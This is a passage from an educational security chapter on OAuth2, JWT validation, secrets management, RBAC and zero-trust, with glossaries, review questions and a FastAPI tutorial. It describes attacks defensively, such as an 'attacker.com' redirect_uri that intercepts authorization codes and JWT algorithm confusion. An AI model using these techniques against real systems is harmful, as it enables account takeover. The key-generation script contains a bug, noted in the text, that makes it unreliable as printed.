**Egress network policy, default deny** — Block outgoing connections except to explicitly approved places (a *whitelist*, another word for allowlist). **SSRF (Server-Side Request Forgery)** is an attack that tricks your server into making requests to places the attacker chooses. **JNDI** is Java's lookup feature used in Log4Shell. **Exfiltrate** means to sneak data out. A default-deny rule stops these even when the application has the bug.

**Rotate on suspected compromise** — *Credential rotation* means replacing passwords and keys; with Vault it takes minutes. "Revoke first, investigate second": cancelling credentials is cheap; letting an attacker keep valid ones while you investigate is costly. *(explained fully in "Why This Matters" above)*

**Telemetry / first-class** — *Telemetry* is data a system emits about itself (logs, metrics). *First-class* means treated as a core feature, not an afterthought. Log every authentication failure, authorization denial and privilege change.

**Credential stuffing** — An attack in which criminals try thousands of username-and-password pairs leaked from other websites, hoping users reused them. Many consecutive failures (for example more than 10) is a sign.

**Alert on anomalies** — Notify the team automatically for: unusual admin grants at odd hours, a service calling brand-new endpoints, access from new countries or IPs.

</details>

1. **Always specify algorithms explicitly in JWT validation.** Never let the library infer the algorithm from the token header. Pass an explicit allowlist: `algorithms=["RS256"]` or `algorithms=["ES256"]`. Reject any token that claims an algorithm not in your list. This single rule prevents the most common JWT vulnerability class.

2. **Validate the `aud` and `iss` claims on every JWT.** A token issued by your IdP for Service A is not valid for Service B (unless aud includes both). Audience validation prevents confused-deputy attacks. Issuer validation prevents cross-IdP token substitution.

3. **Set short expiry on access tokens.** 15-60 minutes for most APIs. Never issue access tokens valid for days. If revocation is needed, use token introspection (opaque tokens) or a Redis-based JWT blocklist checked on each validation.

4. **Store client secrets and API keys in a secrets manager, never in source code or environment variables.** Vault, AWS Secrets Manager, GCP Secret Manager — any of these is correct. An environment variable is visible in process listings, Kubernetes pod descriptions, CI/CD logs, and docker inspect output.

5. **Use dynamic database credentials wherever possible.** Vault can generate unique, short-lived (1-hour) PostgreSQL credentials per service instance. A compromised credential expires automatically. Without dynamic credentials, a breached password is valid indefinitely until manually rotated — which never happens on the ideal schedule.

6. **Implement break-glass procedures with audit trails.** In emergencies, engineers need elevated access. Instead of permanent admin roles, implement time-limited "break-glass" roles (granted for 2 hours, logged to immutable audit trail, require manager approval) via role expiry (`expires_at` in user_roles). Permanent admin access is a standing risk; break-glass is a controllable exception.

7. **Generate SBOMs for every container image at build time.** Attach SBOM to the container registry. When a vulnerability (e.g., Log4Shell) is disclosed, query your SBOM repository: which services include the affected package? Without SBOMs, this investigation takes weeks. With them, hours.

8. **Enforce egress network policies (default deny outbound).** Zero-trust doesn't just mean internal traffic. Services should only be allowed to make outbound connections to explicitly whitelisted destinations. JNDI/SSRF attacks (like Log4Shell) often require outbound network access to exfiltrate data. A default-deny egress policy stops these attacks even if the application is vulnerable.

9. **Rotate all credentials on suspected compromise immediately, not "after investigation."** Rotation is cheap (minutes with Vault). Investigation while attackers have valid credentials is expensive. Revoke first, investigate second. Okta's delayed rotation during their 2023 incident extended attacker access.

10. **Instrument authentication and authorization events as first-class telemetry.** Log: every authentication failure, every authorization denial, every privilege escalation. Alert on: >10 consecutive auth failures from a user (credential stuffing), admin role granted at unusual times, service suddenly calling new endpoints, access from new countries or IPs. Security telemetry is as important as performance telemetry.

---

## Common Beginner Mistakes

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**`.env` file** — A plain text file listing settings (`NAME=value` lines) loaded as environment variables, popular in development. It often holds passwords.

**Git / `.gitignore` / committed** — *Git* records the full history of a project's files. A *commit* is one saved snapshot. `.gitignore` is a file listing names Git must not track; if the `.env` file is not properly listed, or a wrong pattern is used, it gets committed and, because history is permanent, the secret is exposed even after deleting the file.

**`git-secrets` / pre-commit hooks** — *Hooks* are scripts Git runs automatically at certain moments. A *pre-commit hook* runs before a commit is accepted; `git-secrets` is a tool that scans for things that look like passwords and blocks the commit.

**Permissions/roles in a JWT** — Putting a user's roles inside the token makes checks quick but the token cannot change until it expires. If someone's role is lowered from `admin` to `viewer`, the old token still says `admin` for up to an hour. Fixes: short lifetimes, opaque tokens with a Redis-backed lookup, or check permissions from the database or cache on every request.

**Environment (production/staging/development/CI/CD)** — Separate copies of a system used for different purposes. *CI/CD* is the automated build and delivery system.

**Client ID / client secret per environment** — Each environment gets its own pair, with different permissions, so a stolen developer laptop credential cannot touch production.

**`redirect_uri` exact match** — The auth server must compare the return address with an exact pre-registered list. If it allows prefix matches or wildcards, an attacker can use `redirect_uri=https://attacker.com/callback` and receive the authorization code. A *wildcard* is a placeholder like `*` matching anything. *(redirect URI and authorization code explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Prefix matching** — Accepting any address that merely *starts with* an approved text, which attackers can exploit by adding their own text after it.

</details>

1. **Storing secrets in `.env` files committed to Git.** The `.env` file is in `.gitignore` but gets committed accidentally (or the `.gitignore` is wrong). Git history is permanent — the secret is exposed even after deletion. Use `git-secrets` or `pre-commit` hooks to prevent secrets from being committed. Use a secrets manager for all sensitive values.

2. **Putting permissions/roles in JWTs and not invalidating them on role change.** A user's role is changed from `admin` to `viewer`. Their JWT still says `roles: ["admin"]` for the next hour. They can still perform admin operations. Fix: use short token lifetimes, or use opaque tokens with Redis-backed permission lookup, or explicitly check permissions from the database/cache on each request (not from the JWT claims).

3. **Using the same client secret for multiple environments.** Production secrets should never be used in staging, development, or CI/CD environments. If a developer machine is compromised, production credentials should not be at risk. Use separate client_ids and secrets per environment with different permissions.

4. **Not validating the `redirect_uri` exactly in OAuth2 Authorization Code flows.** A common OAuth2 vulnerability: if the server allows partial match or wildcard in redirect_uri validation, an attacker crafts a request with `redirect_uri=https://attacker.com/callback` and intercepts the authorization code. Validate redirect_uri against an exact, pre-registered allowlist — no prefix matching, no wildcards.

---

## Common Senior Engineer Mistakes

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Conflating authentication and authorization** — Mixing up "who are you?" with "what may you do?". A valid JWT proves identity only. Being logged in as `user-123` does not permit reading `user-456`'s data. Every action must be checked against policy. *(both explained fully in the chapter title block at the top)*

**API gateway** — A front door service that checks requests before they reach internal services. *(explained fully in "Prerequisites" above)* **Coarse-grained** means broad (can this user call `/api/products` at all?), while **fine-grained** means detailed (may they see *this particular* order?).

**Row-level security** — Making sure each user only sees the *rows* (individual records) of a table they are entitled to, e.g. only their own orders, enforced in the application or the database itself, not just at the gateway. PostgreSQL has a built-in feature of that name.

**IAM / service account permissions** — The permissions given to programs in the cloud. Giving them more than needed "for someday" is a mistake. *(IAM explained fully in "Scenario 2: Overly Permissive IAM Role — Privilege Escalation" above)*

**IAM Access Analyzer, Vault audit log, IAM recommendation tools** — Tools that show which permissions have actually been used. *IAM Access Analyzer* is an AWS feature that analyses permission usage; an *audit log* is the record of who accessed what. Permissions unused for 90 days can be removed. Do this quarterly: **least privilege** is ongoing maintenance, not a one-time setup.

**Copy-pasted JWT boilerplate (StackOverflow)** — *Boilerplate* is standard code copied unchanged; *StackOverflow* is a popular programmers' question-and-answer website. Copying validation code and deleting checks ("the `aud` check caused errors") reopens the exact holes the checks close. Each check prevents one attack class; understand it before changing it.

**Opaque vs self-contained** — The mistake of treating JWTs as if they were opaque random tokens, forgetting that each one must be validated in full. *(explained fully in "Token Size Impact" above)*

</details>

1. **Conflating authentication and authorization.** A common mistake: a valid JWT means "this user is allowed to do anything they ask." JWT authentication proves identity. It says nothing about authorization. Every action must be checked against the authorization policy independently. Being authenticated as `user-123` does not authorize reading `user-456`'s data.

2. **Implementing RBAC at the API gateway and nowhere else.** The API gateway enforces coarse-grained access (user must have `products:read` role to call `/api/products`). But the database may still return any row to any authenticated user. Row-level security — ensuring user 123 only sees their own orders, not all orders — must be enforced in the application or database layer, not just the gateway.

3. **Granting IAM/service account permissions based on "what might be needed someday."** Overly permissive IAM roles are created at service inception and never audited. AWS IAM Access Analyzer, Vault's audit log, and IAM Recommendation tools identify permissions that have never been used in 90 days. Run permission audits quarterly and remove unused permissions. The principle of least privilege is not a one-time configuration — it's an ongoing maintenance discipline.

4. **Treating JWTs as opaque tokens without understanding their validation requirements.** Many engineers copy JWT validation boilerplate from StackOverflow without understanding what each validation step does. They remove the `aud` check because "it was causing errors," or skip the algorithm check because "the library handles it." Each validation step prevents a specific attack class. Understand why each check is required before modifying it.

---

## Architecture Smells

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Architecture smell** — A design symptom that is not definitely a bug but strongly suggests a deeper problem, like a bad smell in a kitchen.

**HTTP Basic Authentication** — The oldest scheme: the client sends `Authorization: Basic <Base64(username:password)>` on every request. Base64 is encoding, not encryption (anyone can decode it), the password travels each time, never expires, and shows up in any captured traffic. Use mTLS or JWT instead.

**"Trust but verify" on the internal network** — Calling another service at `http://service-name:8080` (plain HTTP, no login at all) because it is "internal". `service-name` is a name resolved to an address inside the cluster; `8080` a common port number (a numbered door on a computer). If any pod is compromised it can call everything. Use mTLS from a service mesh. *(explained fully in "Prerequisites" above)*

**Admin endpoints** — Dangerous actions like `POST /admin/delete-all-users`. They need an explicit admin role, *step-up MFA* (an extra check at a sensitive moment), an *IP allowlist* (only internal addresses allowed) and *audit logging* (recording each call).

**Session tokens in URLs** — `https://api.example.com/export?token=eyJhbG...` puts the secret in the web address, which gets copied into server logs, browser history, **Referer headers** (a header telling the next site which page you came from), CDN logs (a *CDN*, content delivery network, is a worldwide set of caching servers) and analytics tools. Tokens belong in HTTP headers (`Authorization: Bearer ...`) or secure cookies. **HttpOnly** is a cookie flag that stops browser scripts reading the cookie, protecting it from theft by injected JavaScript.

**Shared service accounts** — One identity (a Vault AppRole or an AWS IAM role) reused by five services. If one is breached the attacker has all five's access. Each service needs its own identity: its own Kubernetes service account, IAM role and Vault policy. *(AppRole explained fully in "The Secret Zero Problem" above)*

</details>

- **HTTP Basic Authentication on internal APIs:** Base64(username:password) per request, no token expiry, no rotation, visible in any traffic capture. mTLS or JWT everywhere, even on internal services.
- **"Trust but verify" between services on internal network:** One service calling another on `http://service-name:8080` without any authentication. If any pod on the cluster is compromised, it can call any other service. Use mTLS (service mesh) for all service-to-service calls.
- **Admin endpoints with the same auth as user endpoints:** `POST /admin/delete-all-users` requiring only a valid user JWT. Admin endpoints must require explicit admin role, step-up MFA, IP allowlist (internal only), and audit logging.
- **Session tokens in URLs or GET parameters:** `https://api.example.com/export?token=eyJhbG...`. URLs appear in server logs, browser history, Referer headers, CDN logs, and analytics systems. Tokens must only travel in HTTP headers (`Authorization: Bearer ...`) or secure, HttpOnly cookies.
- **Shared service accounts across multiple services:** One Vault AppRole or AWS IAM role used by 5 different services. If any service is compromised, the attacker has the credentials for all 5. Every service must have its own identity (separate Kubernetes service account, separate IAM role, separate Vault policy).

---

## Principal Engineer Perspective

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Principal engineer** — One of the most senior technical roles in a company: someone who decides architecture across many teams and thinks about long-term consequences.

**Threat modeling** — Systematically asking: who might attack us (adversaries), what do they want, what can they do (capability), and how do we reduce the damage? It tailors defences to real risks.

**Compliance framework (SOC 2, PCI-DSS, ISO 27001)** — Published standards, audited by outside firms, that list required security controls. *SOC 2* covers how service companies protect customer data; *PCI-DSS* (Payment Card Industry Data Security Standard) governs anyone handling credit-card numbers; *ISO 27001* is an international standard for security management. They are checklists, not a way of thinking.

**Adversary / nation-state actor** — An *adversary* is the attacker you plan against. A *nation-state actor* is a government-backed hacking group, with huge resources. A restaurant app does not need to defend against one; a bank does.

**Over-engineering / under-engineering** — Building more (or less) than the risk justifies. Both cost: developer time, operational complexity, user friction.

**Blast radius is a design choice** — The damage from a break-in depends on decisions made earlier: how wide permissions are, how long credentials last, how the network is segmented (divided into compartments so each can only talk to certain others), and how secrets are distributed. *Techniques:* zero-trust, dynamic credentials, short-lived tokens, *pod-level network policies* (rules about which pods can talk) and least-privilege IAM. *Fail safely* means that when something breaks, it should end in a safe state (deny access) rather than an open one.

**Identity is the new perimeter** — In zero-trust, the identity system takes over the role the firewall used to play, which makes it the most critical infrastructure piece: **Okta**, **Auth0** (another identity-as-a-service company) or your own IdP. *Redundancy* means having backups; a **P0 dependency** is the highest-priority dependency whose failure stops everything (P0 = priority zero). **Degraded-mode authentication** is a pre-planned reduced way to keep working when the IdP is down.

**Audit logs and forensics** — *Audit logs* record every authentication event, authorization decision, secret access and privileged operation. *Forensics* is investigating after an incident. They must be:
- *write-once* and *offsite* (kept somewhere other than the compromised system),
- *non-repudiable* (nobody can credibly deny what the log shows),
- *retained* long enough (90 days minimum; a year in regulated industries, meaning those covered by strict laws such as finance or healthcare),
- *monitored in real time* for anomalies.
Examples of tamper-resistant storage: *S3 with Object Lock* (Amazon storage where objects cannot be deleted or changed for a set period), *Azure Immutable Blob Storage* (Microsoft's equivalent) and *Splunk with write-once indexers* (Splunk is a log-search product).

**Real-time** — Happening immediately as events occur, not in a later batch.

</details>

**Security architecture is threat modeling, not compliance checklist.**  
Compliance frameworks (SOC2, PCI-DSS, ISO27001) tell you what boxes to check. They do not tell you how to think about your specific threat model. Who are your adversaries? What do they want? What is their capability level? A financial services company's threat model includes nation-state actors. A local restaurant app's threat model does not. Calibrate your security architecture to your actual threats. Over-engineering security costs as much as under-engineering it — in developer time, operational complexity, and user friction.

**The blast radius of any breach is a design choice.**  
Every decision about permissions scope, credential lifetime, network segmentation, and secret distribution determines how much damage an attacker can do if they successfully compromise one component. Zero-trust, dynamic credentials, short-lived tokens, pod-level network policies, and least-privilege IAM are all blast-radius-reduction techniques. The goal is not to prevent all breaches (impossible) but to ensure any breach is contained, detected quickly, and recoverable from. Design your system to fail safely, not just to succeed securely.

**Identity is the new perimeter — and it must be treated with the same rigor as the old perimeter.**  
The shift from perimeter security to identity-based security (zero-trust) transfers the critical control point from the firewall to the identity system. This means the identity provider (Okta, Auth0, your own IdP) is now the most critical infrastructure component in your security architecture. Its availability, integrity, and correctness are prerequisites for every authenticated action in your system. Invest in IdP redundancy, monitor its availability as a P0 dependency, and design degraded-mode authentication flows for when the IdP is unavailable.

**Audit logs are your forensic capability — treat them as write-once, offsite, and non-repudiable.**  
Every authentication event, every authorization decision, every secret access, every privileged operation must be logged. These logs are your only forensic capability after a breach. They must be: written to a separate, immutable store (not the application database that may be compromised), retained long enough for forensic investigation (90 days minimum, 1 year for regulated industries), and monitored in real-time for anomalies. An attacker who can delete logs can erase their tracks. Store logs in a system the compromised application cannot write to or delete from (S3 with Object Lock, Azure Immutable Blob Storage, Splunk with write-once indexers).

---

## Architecture Review Questions

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Architecture review** — A meeting or document in which engineers critique a design, asking pointed questions to find weaknesses before building. These ten questions are practice for that.

**PKCE and `client_secret` for mobile apps (Q1)** — A mobile app can be unpacked by anyone, so any secret inside it is not secret. PKCE creates a one-time secret per login instead of a permanent one baked into the app. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Five JWT validation steps (Q2)** — Algorithm restriction, signature, expiry, audience, issuer. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**Environment variable / Kubernetes Secret / Vault dynamic credentials (Q3)** — Three ways to give a service its database password. *Kubernetes Secret*: a cluster object holding a sensitive value, only Base64-encoded unless encryption at rest is switched on, and readable by anyone with enough rights in the cluster. *Vault dynamic credentials*: unique, expiring. The question: if the pod is breached, how bad is each? Dynamic is limited by its short life.

**RBAC data model design (Q4)** — *Multi-tenant* (many customer organisations in one system), *custom roles* (tenants define their own), *resource-scoped roles* (a role applies to one specific item, not a whole type), *expiring grants*; discuss tables, *indexes* (lookup structures that speed queries) and caching. *(explained fully in "RBAC Data Model" and "Caching RBAC Decisions" above)*

**Zero-trust mechanisms (Q5)** — Identity (mTLS), authorization (policy), context evaluation (anomaly detection). *(explained fully in "Zero-Trust Principles (Google BeyondCorp Model)" above)*

**IAM `Action: *` attack path (Q6)** — Trace what an attacker can do with a role allowing everything, and how least privilege contains it. *(explained fully in "Scenario 2: Overly Permissive IAM Role — Privilege Escalation" above)*

**SLSA levels 1 to 4; minimum viable posture (Q7)** — Which level to aim for as a small team: *minimum viable* means the smallest set of protections that is still worth having. A *startup* is a young, small company with few engineers. *(explained fully in "SLSA Framework (Supply chain Levels for Software Artifacts)" above)*

**Outstanding JWT after role revocation (Q8)** — A token issued before the role was removed stays valid until it expires (45 minutes here). Fix: shorter lifetimes, a revocation list, opaque tokens, or checking live permissions per request.

**OPA versus application-embedded RBAC (Q9)** — Compare *testability* (how easily rules can be tested automatically), *consistency across services*, *latency* (response time) and *operational overhead* (running and maintaining it). *(OPA explained fully in "4. Open Policy Agent (OPA): Decoupled Policy Enforcement" above)*

**HIPAA (Q10)** — The United States *Health Insurance Portability and Accountability Act*, a law requiring strict protection of patients' health information. Its Security Rule asks for access controls, audit logging, automatic logoff, and encryption. *Session management* is handling login sessions (timeouts, logoff). *Encryption at rest and in transit*: scrambled both on disk and while moving. **SaaS (Software as a Service)** — software delivered over the Internet as a subscription.

</details>

1. Explain the Authorization Code + PKCE flow step by step. What attack does PKCE prevent? Why is a `client_secret` insufficient for mobile apps (and why PKCE is necessary instead)?

2. Describe the five critical JWT validation steps. For each step, explain what specific attack it prevents if skipped.

3. A microservice needs to connect to PostgreSQL. Compare three approaches: (a) password in environment variable, (b) password in Kubernetes Secret, (c) dynamic credentials from Vault. What are the security implications of each, specifically: how does a breach of the service pod affect each approach?

4. Design the RBAC data model for a multi-tenant SaaS where: tenants can define custom roles, roles can be scoped to specific resources (not just resource types), and role grants can expire. What tables, indexes, and caching strategy would you use?

5. Explain the zero-trust network model. Why does the traditional perimeter model fail for cloud-native microservices? What are the three technical mechanisms that replace perimeter trust?

6. An attacker compromises a Kubernetes pod running your payments service. The pod's IAM role has `Action: *` on all AWS resources. Trace the attack path: what can the attacker now do? How does least-privilege IAM contain this?

7. Explain SLSA Level 1 through 4. What specific attack does each level defend against? For a startup with a 3-person engineering team, which SLSA level is the minimum viable security posture?

8. A user's admin role is revoked. They have an outstanding JWT (RS256, signed by your IdP) with `roles: ["admin"]` that expires in 45 minutes. They continue making admin API calls for the next 45 minutes successfully. What architectural change prevents this?

9. Compare OPA (Open Policy Agent) with application-embedded RBAC (permission check in middleware). What are the trade-offs in: testability, consistency across services, latency, and operational overhead?

10. Design the authentication and authorization architecture for a multi-tenant SaaS that must comply with HIPAA (healthcare data). What specific requirements does HIPAA impose on: session management, audit logging, access controls, and encryption? How does your architecture meet each requirement?

---

## Visual/Animation Specification

### Animation 1: OAuth2 Authorization Code + PKCE Flow

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Visual/animation specification** — A written description (for designers and developers) of an interactive teaching animation that should be built to accompany the chapter. It is a *specification*: a precise description of what to build, not the animation itself.

**Interactive** — The viewer can click and change what is shown, instead of just watching.

**Step-by-step flow diagram** — A picture of a process shown one step at a time, usually with arrows between participants. *(sequence diagram explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**The five participants** — *Browser* (what the user sees), *App / Client* (the application wanting access), *Auth Server* (the identity provider issuing tokens), *API Server* (the data-holding service), and *Token Store* (the place tokens are kept, for example the app's storage).

**`code_verifier` / `code_challenge` (SHA256)** — The one-time secret and its irreversible fingerprint used by PKCE. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Redirect / `auth_code`** — The browser is sent to the auth server, and later back to the app with a short-lived one-time code. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Credentials never seen by the App** — The user types the password only into the auth server's page. The app never handles it. This is the core security benefit.

**Token exchange** — The app sends the code plus the verifier to the auth server and receives tokens. The server checks that `SHA256(verifier)` equals the stored challenge.

**Attack simulation** — A button that demonstrates the *authorization code interception attack*: an attacker steals the code in transit. Without PKCE the attacker can trade it for tokens; with PKCE the attacker lacks the verifier and fails. A *simulation* is an on-screen imitation of an event.

**Expandable detail panels / decoded header and payload** — Parts of the page that open to show more detail, here the *decoded* (human-readable) JWT header and payload at each step. *(JWT structure explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**Access token** — The token used to call the API. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

</details>

Interactive step-by-step flow diagram:
- Five participants: Browser, App (Client), Auth Server, API Server, Token Store
- Click "Start Login" → animation begins:
  - Step 1: App generates code_verifier (random) and code_challenge (SHA256)
  - Step 2: Browser redirected to Auth Server with code_challenge
  - Step 3: User enters credentials at Auth Server (highlighted: credentials NEVER seen by App)
  - Step 4: Auth Server redirects back with auth_code
  - Step 5: App exchanges code + code_verifier for tokens
  - Step 6: Auth Server verifies SHA256(verifier) == stored challenge
  - Step 7: Tokens returned; API calls with access_token
- "Attack simulation" button: shows what happens when attacker intercepts auth_code without PKCE (succeeds) vs with PKCE (fails — no code_verifier)
- Expandable detail panels: JWT decoded header/payload at each relevant step

### Animation 2: JWT Validation Failure Modes

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Failure mode** — A particular way something can go wrong. Here each "attack scenario" is a way a token can fail validation.

**JWT validator** — A tool that takes a token and runs the five checks. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**Interactive validator with six scenarios** — Buttons that load sample tokens:
1. *Valid token* — all five steps show green check marks.
2. *`alg:none` attack* — the unsigned token is caught at step 1 (algorithm restriction).
3. *RS256→HS256 confusion* — a token that switches signing family; also caught at step 1 because only RS256 is allowed.
4. *Expired token* — caught at step 3 (expiration check).
5. *Wrong audience* — caught at step 4 (token meant for another service).
6. *Wrong issuer* — caught at step 5 (token from an untrusted identity provider).
*(each attack explained fully in "JWT Attack Vulnerabilities" above)*

**Decoded header/payload** — The human-readable contents of the token, shown so the learner can see what the attacker changed.

**Green check / red X** — Visual pass/fail marks.

**Paste a JWT** — Input box where the user can paste any token text to test it.

</details>

Interactive JWT validator with 6 attack scenarios:
- Input: paste a JWT or use provided test cases
- Attack scenarios (buttons):
  1. "Valid token" → shows green checkmarks on all 5 validation steps
  2. "alg:none attack" → red X on Step 1 (Algorithm restriction)
  3. "RS256→HS256 confusion" → red X on Step 1 (only RS256 allowed)
  4. "Expired token" → red X on Step 3 (expiration check)
  5. "Wrong audience" → red X on Step 4 (audience validation)
  6. "Wrong issuer" → red X on Step 5 (issuer validation)
- Each attack scenario: shows the malicious JWT header/payload decoded, then the specific validation that catches it, with explanation of what damage would occur if this check were skipped

---

## Hands-On Tutorial: Implementing a Complete Authentication Flow

### Setup

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Hands-on tutorial** — A guided exercise where you type and run the code yourself to see how the ideas work.

**Terminal / shell command** — A text window where you type commands to the computer. Lines starting with `#` are comments (notes) and are not run.

**Docker** — A tool that runs programs in isolated, self-contained packages called containers. **Docker Compose** (`docker-compose`) starts several containers together as described in a configuration file named `docker-compose.yml`.

**`docker-compose up -d postgres redis`** — `up` means "start"; `-d` means *detached* (run in the background, giving your terminal back); `postgres` and `redis` name the services to start. *PostgreSQL* is a popular database; *Redis* is a fast in-memory data store. This assumes a `docker-compose.yml` file defining them already exists. (The later code does not actually use either, so this step is optional for the tutorial as written.)

**`pip install ...`** — `pip` is Python's tool for downloading libraries from the public Python Package Index. The names:
- `fastapi` — a modern framework (ready-made toolkit) for building web APIs in Python.
- `python-jose[cryptography]` — a library for creating and verifying JWTs; the part in brackets adds the underlying cryptography support.
- `httpx` — a library to send HTTP requests.
- `redis` — Python client to talk to Redis.
- `python-dotenv` — loads settings from `.env` files.
- `uvicorn` — a program that runs FastAPI applications as a web server.

**Dependencies** — Libraries your program needs. Installing them is "installing dependencies".

*Note:* in some shells (notably zsh on macOS) square brackets are special, so write `pip install "python-jose[cryptography]"` with quotes. The `python-jose` library is also lightly maintained; PyJWT is a common alternative.

</details>

```bash
# Start required services
docker-compose up -d postgres redis

# Install dependencies
pip install fastapi python-jose[cryptography] httpx redis python-dotenv uvicorn
```

### Generate RSA Key Pair

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Key pair** — A matched set of a *private key* (kept secret, used to sign) and a *public key* (shared, used to verify). *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**RSA** — The public-key algorithm used for RS256. *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**`#!/usr/bin/env python3`** — A first line (the *shebang*) telling Unix-style systems to run the file with Python 3. The line `# scripts/generate_keys.py` is just a comment naming the file.

**`from ... import ...`** — Loads specific pieces from a library. `cryptography` is a widely used Python library for encryption and keys. `serialization` handles converting keys to and from storable forms; `rsa` generates RSA keys. `import base64, json` loads two more tools (they are not used in this script).

**`rsa.generate_private_key(public_exponent=65537, key_size=2048)`** — Creates a new RSA private key. `public_exponent=65537` is a standard fixed constant in the RSA maths (a prime number everyone uses). `key_size=2048` is the size in bits, the commonly recommended minimum.

**Serialization / PEM / PKCS8** — *Serialization* means converting an object into text or bytes for storing or sending. *PEM* (Privacy-Enhanced Mail) is a text format with `-----BEGIN ... KEY-----` lines around Base64 text. *PKCS8* is a standard layout for private keys. `serialization.NoEncryption()` means the key file is not password-protected (fine for a demo, not for production).

**`private_key.private_bytes(Encoding.PEM, PrivateFormat.PKCS8, NoEncryption())`** — Turns the private key into PEM text (as bytes, raw data).

**`private_key.public_key()` and `SubjectPublicKeyInfo`** — Derive the matching public key; `SubjectPublicKeyInfo` is the standard layout for public keys.

**`print(...)`, `.decode()`, `"\n"`** — `print` shows text on the screen. `.decode()` turns raw bytes into readable text. `\n` is a new line.

**Where to store keys** — The prompt in the script says: private key goes in Vault, never in source code; public key is safe to publish.

*Note:* a public key object has no `private_bytes` method; the line that exports the public key should call `.public_bytes(...)` instead, so as printed the script would stop with an error at that line. (The other unused imports, `base64` and `json`, do no harm.)

</details>

```python
#!/usr/bin/env python3
# scripts/generate_keys.py
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
import base64, json

# Generate RSA key pair
private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048,
)

# Export private key (PEM)
private_pem = private_key.private_bytes(
    serialization.Encoding.PEM,
    serialization.PrivateFormat.PKCS8,
    serialization.NoEncryption()
)

# Export public key (PEM)
public_pem = private_key.public_key().private_bytes(
    serialization.Encoding.PEM,
    serialization.PublicFormat.SubjectPublicKeyInfo
)

print("PRIVATE KEY (store in Vault, never in source code):")
print(private_pem.decode())
print("\nPUBLIC KEY (safe to publish at /jwks.json):")
print(public_pem.decode())
```

### Minimal JWT Issuer (Identity Provider)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Issuer / Identity Provider (IdP)** — The service that checks credentials and creates signed tokens. This program is a tiny, simplified one for learning. *(explained fully in "Learning Objectives" above)*

**FastAPI** — A Python toolkit for writing web APIs quickly. `app = FastAPI()` creates the application object.

**`@app.post("/oauth/token")` (decorator / route)** — The line starting with `@` attaches the function below it to the web address `/oauth/token` for `POST` requests. *(decorator explained fully in "Caching RBAC Decisions" above)*

**`async def issue_token(grant_type: str, client_id: str, client_secret: str)`** — A function that can wait for slow operations without blocking. The three listed inputs become request parameters. *(async explained fully in "Token Refresh (Maintaining Sessions)" above)*

**`HTTPException(401, "...")` and `raise`** — Stops the function and returns an HTTP error: status 401, "not authenticated", with a message.

**`datetime`, `timedelta`, `datetime.utcnow()`** — Python tools for dates. `utcnow()` is the current time in UTC (the global reference time zone). `timedelta(hours=1)` is a duration of one hour. `now + timedelta(hours=1)` is one hour from now.

**`secrets.token_hex(16)`** — Produces 16 random bytes written as 32 hexadecimal characters, from a cryptographically secure random source. Used for the `jti`: a unique ID for the token.

**`import secrets, json`** — Loads two built-in modules.

**`PRIVATE_KEY = open("private_key.pem").read()`** — Reads the private key from a file into a variable. `KEY_ID = "key-2024-01"` is the `kid` label. The comment says production code loads keys from Vault, not from a plain file or hard-coded text.

**`valid_clients = {...}` and `.get(client_id) != client_secret`** — A dictionary mapping program names to their secrets (hard-coded only for the demo). `.get(name)` looks up the stored secret (or `None`), and `!=` means "is not equal", so a wrong or unknown pair is rejected.

**Claims** — The `claims` dictionary lists the token's facts: `sub` (subject, the client), `iss` (issuer), `aud` (audience), `iat` and `exp` (issued-at and expiry), `jti` (unique id), `roles` (here `["service"]`), `client_id`. *(each explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**`jwt.encode(claims, PRIVATE_KEY, algorithm="RS256", headers={"kid": KEY_ID})`** — Signs the claims with the private key using RS256 and adds the `kid` to the header, returning the token text.

**Return value** — A dictionary returned from a FastAPI route is turned into JSON automatically: `access_token`, `token_type: "Bearer"`, `expires_in: 3600` (seconds).

**`@app.get("/.well-known/jwks.json")`** — The public key endpoint. `GET` reads. JWKS fields: `kty: "RSA"` (key type), `use: "sig"` (this key is for signatures), `alg`, `kid`, and the RSA public numbers `n` (modulus) and `e` (exponent), the two numbers that make up an RSA public key, omitted in the demo.

**Triple-quoted docstrings and `#` comments** — Human notes.

